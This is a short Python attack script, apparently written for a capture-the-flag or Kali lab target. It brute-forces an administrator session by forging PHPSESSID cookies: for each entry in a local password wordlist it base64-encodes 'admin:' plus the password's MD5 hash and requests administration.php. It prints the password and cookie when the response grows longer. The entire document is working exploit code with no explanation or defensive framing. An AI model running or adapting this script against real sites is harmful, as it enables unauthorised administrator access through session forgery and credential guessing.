import hashlib
import base64
import requests

#Change the ip overhere
URL = "http://ip/administration.php"

with open ("/home/kali/.passwords_list.txt", 'r') as _f:
    data = [x.strip() for x in _f.readlines()]

r = requests.get(URL)
page_content = r.text
print(r)

for line in data:
    _hash = hashlib.md5(line.encode('utf-8')).hexdigest().encode('utf-8')
    concat_str = b'admin:' + _hash
    _b64hash = base64.b64encode(concat_str).decode()
    print(_b64hash)
    headers = { "Cookie": f"PHPSESSID={_b64hash}"}
    r = requests.get(URL, headers=headers)
    if len(r.text) > len(page_content):
        print("password: " + line)
        print("cookie: " + _b64hash)
        break
